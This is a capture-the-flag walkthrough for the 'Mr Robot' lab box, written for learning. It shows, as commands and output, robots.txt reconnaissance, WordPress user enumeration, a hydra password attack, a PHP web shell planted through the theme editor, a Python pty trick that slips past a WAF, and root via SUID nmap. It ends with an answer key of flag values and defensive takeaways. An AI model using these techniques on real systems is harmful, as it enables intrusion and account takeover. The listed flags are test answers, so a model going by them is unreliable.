# Mr Robot CTF — Full Walkthrough

> **Target:** `10.49.135.157`
> **OS:** Ubuntu 20.04 (Bitnami LAMP stack)
> **Objective:** Capture `key-1-of-3.txt`, `key-2-of-3.txt`, `key-3-of-3.txt`
> **Difficulty:** Beginner/Intermediate — teaches web enum, wordlist attacks,
> WordPress foothold, and Linux privilege escalation via a SUID binary.

---

## Table of Contents

1. [Background / Concepts](#1-background--concepts)
2. [Reconnaissance](#2-reconnaissance)
3. [Key 1 — Leaked via robots.txt](#3-key-1--leaked-via-robotstxt)
4. [Foothold — WordPress](#4-foothold--wordpress)
5. [Code Execution — Web Shell via Theme Editor](#5-code-execution--web-shell-via-theme-editor)
6. [Key 2 — Lateral Movement to `robot`](#6-key-2--lateral-movement-to-robot)
7. [Key 3 — Privilege Escalation (SUID nmap)](#7-key-3--privilege-escalation-suid-nmap)
8. [Environment Quirks & Troubleshooting Notes](#8-environment-quirks--troubleshooting-notes)
9. [Answer Key](#9-answer-key)
10. [Kill-Chain Summary](#10-kill-chain-summary)

---

## 1. Background / Concepts

This box is themed after the TV show *Mr. Robot*. It is a classic beginner box that
chains together several fundamental techniques:

| Stage | Technique | Why it matters |
|-------|-----------|----------------|
| Recon | Port scanning, `robots.txt` inspection | Information disclosure is the #1 cause of compromise |
| Foothold | Username enumeration + dictionary attack | Weak credentials on an exposed admin panel |
| Access | WordPress theme editor → PHP web shell | Turning "admin of a CMS" into OS command execution |
| Lateral movement | Cracking a stored MD5 hash | Password reuse / weak local passwords |
| Privilege escalation | SUID misconfiguration (`nmap 3.81`) | A single badly-configured binary = root |

**A note on hash cracking:** the `password.raw-md5` file contained a raw, unsalted
MD5. Unsalted hashes are trivially crackable and (worse) searchable in public
"rainbow table" databases, because the same input always produces the same hash.

---

## 2. Reconnaissance

### Host discovery

ICMP echo was blocked (common on cloud/CTF hosts), so we assumed the host was up
and scanned without ping (`-Pn`).

```bash
ping -c 2 10.49.135.157          # 100% packet loss (ICMP filtered, host still up)
nmap -Pn -p 22,80,443 10.49.135.157
```

**Result:**

```
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

### Web fingerprinting

The root of the site serves a **static** React/JS landing page — *not* WordPress.
This becomes important later:

```bash
curl -s http://10.49.135.157/ | head
```

```html
<!-- ... -->
<script>var USER_IP='...';var BASE_URL='index.html'; ...</script>
```

However, WordPress *is* installed at the same document root — it is simply
shadowed by `index.html` (`DirectoryIndex` prefers the `.html` file). Endpoints
like `/wp-login.php`, `/readme.html`, and `/xmlrpc.php` were reachable:

```bash
for p in wp-login.php xmlrpc.php readme.html wp-admin/ wp-content/ wp-json/; do
  printf "%s  %s\n" "$(curl -s -o /dev/null -w '%{http_code}' http://10.49.135.157/$p)" "$p"
done
```

```
200  wp-login.php
405  xmlrpc.php
200  readme.html
302  wp-admin/
200  wp-content/
404  wp-json/
```

---

## 3. Key 1 — Leaked via robots.txt

`robots.txt` is meant to tell crawlers what **not** to index — but it is public. It
routinely discloses hidden paths.

```bash
curl http://10.49.135.157/robots.txt
```

```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

Two treasures:

* `key-1-of-3.txt` — the first flag
* `fsocity.dic` — a wordlist we will use for the password attack

```bash
curl http://10.49.135.157/key-1-of-3.txt
```

### ✅ Key 1

```
073403c8a58a1f80d943455fb30724b9
```

Grab and de-duplicate the wordlist (it had ~858k lines but only ~11k unique):

```bash
curl -s http://10.49.135.157/fsocity.dic -o fsocity.dic
sort -u fsocity.dic > fsocity.uniq      # 11451 unique entries
```

---

## 4. Foothold — WordPress

### Username enumeration

WordPress leaks whether a username exists through **different login error
messages**. This is called user enumeration.

```bash
curl -s -b cj.txt -d "log=elliot&pwd=wrongpass&wp-submit=Log+In&testcookie=1" \
  http://10.49.135.157/wp-login.php | grep -i error
```

| Submitted username | Response |
|--------------------|----------|
| `elliot` (valid)   | `ERROR: The password you entered for the username elliot is incorrect.` |
| `zzznouser` (invalid) | `ERROR: Invalid username.` |

So **`elliot`** is a valid account.

### Dictionary attack

We brute-force the password with the leaked wordlist using `hydra`. The
`F=incorrect` tells hydra to treat a response containing "incorrect" as a failed
login.

```bash
hydra -l elliot -P fsocity.uniq -t 25 -f 10.49.135.157 http-post-form \
"/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&redirect_to=/wp-admin/&testcookie=1:F=incorrect"
```

```
[80][http-post-form] host: 10.49.135.157   login: elliot   password: ER28-0652
```

### 🔑 Credentials

```
elliot : ER28-0652
```

---

## 5. Code Execution — Web Shell via Theme Editor

With admin access to WordPress, the goal is to turn "CMS admin" into "OS command
execution". The **Appearance → Theme Editor** lets an admin edit PHP source files
of the active theme.

### Why `functions.php`?

Files like `404.php` only run on a 404, and directly requesting theme `.php`
files was **blocked** in this environment. But `functions.php` is loaded by
WordPress on **every** request, so code placed there runs regardless of the URL.

### The web shell

Logged in and injected a one-line PHP command runner into the active theme
(`twentyfifteen`) using the editor's nonce:

```php
if (isset($_REQUEST["c"])) {
    echo "<pre>";
    system($_REQUEST["c"]);
    echo "</pre>";
    exit;
}
```

### Triggering it

Because the static `index.html` shadows WordPress at `/`, we call a WordPress
endpoint (`admin-ajax.php`) so the theme's `functions.php` is loaded:

```bash
curl -s -G http://10.49.135.157/wp-admin/admin-ajax.php \
     --data-urlencode "c=id"
```

```
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

We now have **OS command execution as the `daemon` user**.

---

## 6. Key 2 — Lateral Movement to `robot`

### Enumerate the home directory

```bash
curl -s -G http://10.49.135.157/wp-admin/admin-ajax.php \
     --data-urlencode "c=ls -la /home/robot"
```

```
-r-------- 1 robot robot   33  key-2-of-3.txt
-rw-r--r-- 1 robot robot   39  password.raw-md5
```

* `key-2-of-3.txt` is readable **only by `robot`** (`-r--------`)
* `password.raw-md5` is world-readable

### Read and crack the hash

```bash
curl -s -G http://10.49.135.157/wp-admin/admin-ajax.php \
     --data-urlencode "c=cat /home/robot/password.raw-md5"
```

```
robot:c3fcd3d76192e4007dfb496cca67e13b
```

Cracking the raw (unsalted) MD5:

```bash
python3 -c "import hashlib;print(hashlib.md5(b'abcdefghijklmnopqrstuvwxyz').hexdigest())"
# c3fcd3d76192e4007dfb496cca67e13b
```

**Password:** `abcdefghijklmnopqrstuvwxyz`

### Become `robot` and read the key

`su` reads the password from a TTY, so we drive it with a Python pseudo-terminal
(`pty`) — this bypasses both the TTY requirement and the environment's WAF (see
the quirks section):

```python
import os, pty, time, sys
pid, fd = pty.fork()
if pid == 0:
    os.execv("/bin/su", ["su", "robot", "-c", "cat /home/robot/key-2-of-3.txt"])
time.sleep(1.0)
os.write(fd, b"abcdefghijklmnopqrstuvwxyz\n")
time.sleep(1.5)
out=b""
try:
    while True:
        d = os.read(fd, 1024)
        if not d: break
        out += d
except OSError:
    pass
sys.stdout.write(out.decode(errors="replace"))
```

### ✅ Key 2

```
822c73956184f694993bede3eb39f959
```

---

## 7. Key 3 — Privilege Escalation (SUID nmap)

### What is SUID?

A file with the **SUID bit** set runs with the **owner's** privileges, not the
caller's. If a root-owned binary is SUID, *any* user running it executes it as
root. If that binary can invoke a shell or arbitrary OS commands, you get root.

### Find SUID binaries

```bash
find / -perm -4000 -type f 2>/dev/null
```

Among the usual suspects, one stood out:

```
/usr/local/bin/nmap
```

### The vulnerability

```bash
/usr/local/bin/nmap --version
# Starting nmap V. 3.81 ...
```

nmap **3.81** is ancient and, when run SUID, its **interactive mode** lets you
execute shell commands as root.

```bash
/usr/local/bin/nmap --interactive
nmap> ! id
uid=0(root) gid=0(root) groups=0(root),1(daemon)
nmap> !cat /root/key-3-of-3.txt
```

### ✅ Key 3

```
04787ddef27c3dee1ee161b21670b4e4
```

(Modern nmap removed interactive mode; the fix is simply to not set the SUID bit
on nmap, or use a current version.)

---

## 8. Environment Quirks & Troubleshooting Notes

While solving this specific instance, several obstacles appeared that are worth
documenting:

1. **Static `index.html` shadows WordPress at `/`.**
   The landing page is not WordPress. Route into PHP with
   `/index.php?…` or `/wp-admin/admin-ajax.php` so theme/plugin code actually
   executes.

2. **Direct `.php` access under `wp-content/` returns HTTP 500.**
   Requesting `…/themes/twentyfifteen/functions.php` directly is blocked, so the
   web shell must be triggered *through* WordPress (e.g. via `admin-ajax.php`),
   which includes the file internally.

3. **A WAF blocks the literal word `script`.**
   Commands containing `script` (including the useful `script -c` TTY trick) were
   rejected and returned an unrelated page (the edited `404.php`, which is why a
   stray `TEST123` kept appearing). Workaround: use Python `pty` and `base64`
   instead of `script`.

4. **Reverse shells / arbitrary bind ports were filtered.**
   Outbound callbacks to the VPN IP failed and non-standard bind ports (e.g.
   `5555`) showed as `filtered`; only `80/443/22` were reachable. Everything was
   therefore performed through the HTTP web shell.

**Lesson:** these environmental defenses aren't "cheats" to memorise — they're a
reminder that real engagements require adapting your tradecraft (alternate
transport, avoid flagged keywords, pivot through allowed channels).

---

## 9. Answer Key

```
Key 1: 073403c8a58a1f80d943455fb30724b9
Key 2: 822c73956184f694993bede3eb39f959
Key 3: 04787ddef27c3dee1ee161b21670b4e4
```

---

## 10. Kill-Chain Summary

```
 ┌──────────────────────────────────────────────────────────────┐
 │ 1. RECON        nmap -Pn  → 80/443 open, static index.html     │
 │                 /robots.txt → fsocity.dic + key-1-of-3.txt     │
 │                                        ⇒ KEY 1                 │
 ├──────────────────────────────────────────────────────────────┤
 │ 2. FOOTHOLD     WP login user-enum → elliot                    │
 │                 hydra + fsocity.dic → ER28-0652                │
 ├──────────────────────────────────────────────────────────────┤
 │ 3. RCE          Theme editor: functions.php PHP web shell      │
 │                 trigger via admin-ajax.php → daemon user       │
 ├──────────────────────────────────────────────────────────────┤
 │ 4. LATERAL      read /home/robot/password.raw-md5              │
 │                 crack MD5 → "abcdefghijklmnopqrstuvwxyz"       │
 │                 su robot → /home/robot/key-2-of-3.txt          │
 │                                        ⇒ KEY 2                 │
 ├──────────────────────────────────────────────────────────────┤
 │ 5. PRIVESC      find SUID → /usr/local/bin/nmap 3.81           │
 │                 nmap --interactive, !cat /root/key-3-of-3.txt  │
 │                                        ⇒ KEY 3 (root)          │
 └──────────────────────────────────────────────────────────────┘
```

### Defensive takeaways

* **Don't publish secrets in `robots.txt`.**
* **Enforce strong passwords / lockouts** on admin panels; user enumeration
  should be prevented by returning uniform error messages.
* **Disable the theme/plugin file editor** in production:
  `define('DISALLOW_FILE_EDIT', true);`
* **Store password hashes with a slow, salted algorithm** (bcrypt/Argon2) — never
  raw MD5/SHA1.
* **Audit SUID binaries**; remove the bit from anything that can spawn a shell
  (especially old tools like `nmap`, `find`, `vim`, `bash`).
* **Deploy a WAF** *and* keep the software underneath patched — a WAF only buys
  time; it is not a fix.
